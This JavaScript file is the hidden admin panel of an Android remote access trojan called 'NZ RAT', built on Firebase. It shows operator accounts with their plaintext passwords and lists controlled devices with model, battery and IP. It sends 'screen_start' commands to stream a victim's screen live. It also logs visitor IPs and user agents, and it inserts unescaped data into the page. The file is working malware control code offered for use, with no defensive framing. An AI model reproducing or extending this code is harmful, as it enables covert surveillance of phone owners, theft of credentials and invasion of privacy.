// ============================================================
// NZ RAT - Hidden Admin Core
// Path is obfuscated. Only Firebase Auth admin role can enter.
// ============================================================

let currentAdmin = null;

auth.onAuthStateChanged((user) => {
  if (!user) {
    // Show login form instead of redirecting to public index
    document.body.innerHTML = `
      <div class="auth-body" style="display:flex;align-items:center;justify-content:center;min-height:100vh;background:#0a0a0a">
        <div class="auth-box" style="max-width:380px;width:100%;padding:28px;background:#111;border:1px solid #2a2a2a;border-radius:12px">
          <h2 style="font-family:Orbitron,sans-serif;color:#ff2d55;text-align:center;margin-bottom:20px">ADMIN ACCESS</h2>
          <input type="email" id="aEmail" placeholder="Admin Gmail" style="width:100%;padding:12px;margin-bottom:10px;background:#0d0d0d;border:1px solid #2a2a2a;border-radius:8px;color:#e0e0e0"/>
          <input type="password" id="aPass" placeholder="Password" style="width:100%;padding:12px;margin-bottom:10px;background:#0d0d0d;border:1px solid #2a2a2a;border-radius:8px;color:#e0e0e0"/>
          <button onclick="adminLogin()" style="width:100%;padding:13px;background:linear-gradient(135deg,#c41e3a,#8b0000);border:none;border-radius:8px;color:#fff;font-weight:700;cursor:pointer;letter-spacing:1px">LOGIN</button>
          <p id="aStatus" style="text-align:center;margin-top:12px;font-size:13px;color:#ff2d55"></p>
        </div>
      </div>`;
    return;
  }
  db.ref('users/' + user.uid).once('value').then(snap => {
    const u = snap.val();
    if (!u || u.role !== 'admin' || u.status !== 'approved') {
      auth.signOut();
      document.getElementById('aStatus') && (document.getElementById('aStatus').textContent = 'Not authorized');
      return;
    }
    currentAdmin = user;
    document.getElementById('adminEmail') && (document.getElementById('adminEmail').textContent = u.email || 'ADMIN');
    loadAll();
  });
});

function adminLogin() {
  const email = document.getElementById('aEmail').value.trim();
  const pass = document.getElementById('aPass').value;
  document.getElementById('aStatus').textContent = 'Checking...';
  auth.signInWithEmailAndPassword(email, pass)
    .then(() => location.reload())
    .catch(e => { document.getElementById('aStatus').textContent = e.message; });
}

function logout() {
  auth.signOut().then(() => location.reload());
}

function showSec(name, el) {
  document.querySelectorAll('.hidden-sec').forEach(s => s.classList.remove('active'));
  document.getElementById('sec-' + name).classList.add('active');
  document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
  if (el) el.classList.add('active');
  const titles = { overview:'Admin Overview', pending:'Access Requests', users:'All Users', devices:'All Devices', visitors:'Visitors IP Log' };
  document.getElementById('pageTitle').textContent = titles[name] || name;
}

function loadAll() {
  loadOverview();
  loadPending();
  loadUsers();
  loadDevices();
  loadVisitors();
}

function loadOverview() {
  db.ref('users').on('value', snap => {
    const users = snap.val() || {};
    const list = Object.values(users);
    document.getElementById('statUsers').textContent = list.length;
    document.getElementById('statPending').textContent = list.filter(u => u.status === 'pending').length;
    let total = 0, online = 0;
    list.forEach(u => {
      if (u.devices) {
        Object.values(u.devices).forEach(d => {
          total++;
          if (d.lastSeen && Date.now() - d.lastSeen < 90000) online++;
        });
      }
    });
    document.getElementById('statDevices').textContent = total;
    document.getElementById('statOnline').textContent = online;
  });
}

function loadPending() {
  db.ref('pendingRequests').on('value', snap => {
    const reqs = snap.val() || {};
    const container = document.getElementById('pendingList');
    const entries = Object.entries(reqs);
    if (entries.length === 0) {
      // also check users with pending status
      db.ref('users').once('value').then(uSnap => {
        const users = uSnap.val() || {};
        const pending = Object.entries(users).filter(([id,u]) => u.status === 'pending');
        if (pending.length === 0) {
          container.innerHTML = '<p style="color:#888">No pending requests.</p>';
          return;
        }
        container.innerHTML = pending.map(([uid,u]) => pendingCard(uid, u.name, u.email, u.passwordHint || u.password || '—', u.ip, u.createdAt, null)).join('');
      });
      return;
    }
    container.innerHTML = entries.map(([key, r]) => pendingCard(r.uid, r.name, r.email, r.password, r.ip, r.requestedAt, key)).join('');
  });
}

function pendingCard(uid, name, email, password, ip, time, reqKey) {
  return `
    <div class="pending-row" style="flex-wrap:wrap;gap:10px">
      <div style="flex:1;min-width:200px">
        <strong style="color:#e0e0e0;font-size:15px">${name || '—'}</strong><br>
        <span style="font-size:13px;color:#aaa">Gmail: ${email}</span><br>
        <span style="font-size:13px;color:#ff2d55">Password: ${password || '—'}</span><br>
        <span style="font-size:12px;color:#888">IP: ${ip || '—'} | ${time ? new Date(time).toLocaleString() : '—'}</span>
      </div>
      <div class="actions">
        <button class="btn-approve" onclick="approveUser('${uid}','${reqKey || ''}')">ACCEPT</button>
        <button class="btn-reject" onclick="rejectUser('${uid}','${reqKey || ''}')">BLOCK</button>
      </div>
    </div>`;
}

function approveUser(uid, reqKey) {
  db.ref('users/' + uid).update({
    status: 'approved',
    approvedAt: Date.now(),
    approvedBy: currentAdmin.uid
  }).then(() => {
    // Notification for user
    db.ref('notifications/' + uid).push({
      type: 'approved',
      message: 'Your request has been accepted. You can now use NZ RAT.',
      time: Date.now(),
      read: false
    });
    if (reqKey) db.ref('pendingRequests/' + reqKey).remove();
    alert('User approved. Notification sent.');
  });
}

function rejectUser(uid, reqKey) {
  if (!confirm('Block / reject this user?')) return;
  db.ref('users/' + uid).update({ status: 'banned' }).then(() => {
    if (reqKey) db.ref('pendingRequests/' + reqKey).remove();
  });
}

function loadUsers() {
  db.ref('users').on('value', snap => {
    const users = snap.val() || {};
    const tbody = document.querySelector('#usersTable tbody');
    tbody.innerHTML = Object.entries(users).map(([uid, u]) => {
      const dc = u.devices ? Object.keys(u.devices).length : 0;
      return `<tr>
        <td>${u.name || '—'}</td>
        <td>${u.email || '—'}</td>
        <td style="color:#ff2d55">${u.passwordHint || '—'}</td>
        <td style="color:${u.status==='approved'?'#00c853':u.status==='pending'?'#ffab00':'#ff2d55'}">${u.status}</td>
        <td>${u.ip || '—'}</td>
        <td>${dc}</td>
        <td>${u.lastLogin ? new Date(u.lastLogin).toLocaleString() : '—'}</td>
        <td>
          ${u.role !== 'admin' ? `
            <button class="cmd-btn" style="padding:4px 8px;font-size:11px" onclick="banUser('${uid}')">Block</button>
            <button class="cmd-btn" style="padding:4px 8px;font-size:11px" onclick="approveUser('${uid}','')">Approve</button>
          ` : '<span style="color:#ff2d55">ADMIN</span>'}
        </td>
      </tr>`;
    }).join('');
  });
}

function banUser(uid) {
  if (confirm('Block this user permanently?')) {
    db.ref('users/' + uid).update({ status: 'banned' });
  }
}

function loadDevices() {
  db.ref('users').on('value', snap => {
    const users = snap.val() || {};
    const grid = document.getElementById('adminDeviceGrid');
    let html = '';
    Object.entries(users).forEach(([uid, u]) => {
      if (!u.devices) return;
      Object.entries(u.devices).forEach(([did, d]) => {
        const online = d.lastSeen && (Date.now() - d.lastSeen < 90000);
        html += `
          <div class="device-card">
            <span class="badge">${u.name || u.email}</span>
            <h3><span class="status-dot ${online?'online':'offline'}"></span>${d.model || did.substring(0,8)}</h3>
            <div class="meta">
              Owner: ${u.email}<br>
              Android ${d.androidVersion||'?'} | Batt ${d.battery||'?'}%<br>
              IP: ${d.ip||'—'}<br>
              Last: ${d.lastSeen ? new Date(d.lastSeen).toLocaleString() : '—'}
            </div>
            <button class="cmd-btn" style="margin-top:10px;width:100%" onclick="adminViewDevice('${uid}','${did}')">Live View / Control</button>
          </div>`;
      });
    });
    grid.innerHTML = html || '<p style="color:#888">No devices online.</p>';
  });
}

function adminViewDevice(ownerUid, deviceId) {
  // Open a simple live view modal / new section
  const path = 'users/' + ownerUid + '/devices/' + deviceId;
  // Start screen
  db.ref(path + '/commands').push({ cmd: 'screen_start', timestamp: Date.now(), status: 'pending', byAdmin: true });
  // Listen frame
  const win = window.open('', '_blank', 'width=420,height=720');
  win.document.write(`
    <html><head><title>Live - ${deviceId}</title>
    <style>body{margin:0;background:#000;color:#fff;font-family:sans-serif;text-align:center}
    img{max-width:100%;max-height:90vh} .bar{padding:8px;background:#111;font-size:12px}</style></head>
    <body><div class="bar">NZ ADMIN LIVE | ${ownerUid.substring(0,8)}... / ${deviceId.substring(0,8)}</div>
    <img id="f" /><p id="s">Waiting for frames...</p>
    <script src="https://www.gstatic.com/firebasejs/10.7.1/firebase-app-compat.js"><\/script>
    <script src="https://www.gstatic.com/firebasejs/10.7.1/firebase-database-compat.js"><\/script>
    <script>
      firebase.initializeApp(${JSON.stringify(firebaseConfig)});
      firebase.database().ref('${path}/screen').on('value', s => {
        const d = s.val();
        if (d && d.frame) {
          document.getElementById('f').src = 'data:image/jpeg;base64,' + d.frame;
          document.getElementById('s').textContent = d.status || '';
        }
      });
    <\/script></body></html>`);
}

function loadVisitors() {
  db.ref('visitors').limitToLast(100).on('value', snap => {
    const data = snap.val() || {};
    const rows = Object.values(data).reverse();
    const tbody = document.querySelector('#visitorsTable tbody');
    tbody.innerHTML = rows.map(v => `
      <tr>
        <td style="color:#ff2d55">${v.ip || '—'}</td>
        <td>${v.page || '—'}</td>
        <td>${v.time ? new Date(v.time).toLocaleString() : '—'}</td>
        <td style="font-size:11px;max-width:280px;overflow:hidden;text-overflow:ellipsis">${v.ua || v.userAgent || '—'}</td>
      </tr>`).join('');
  });
}
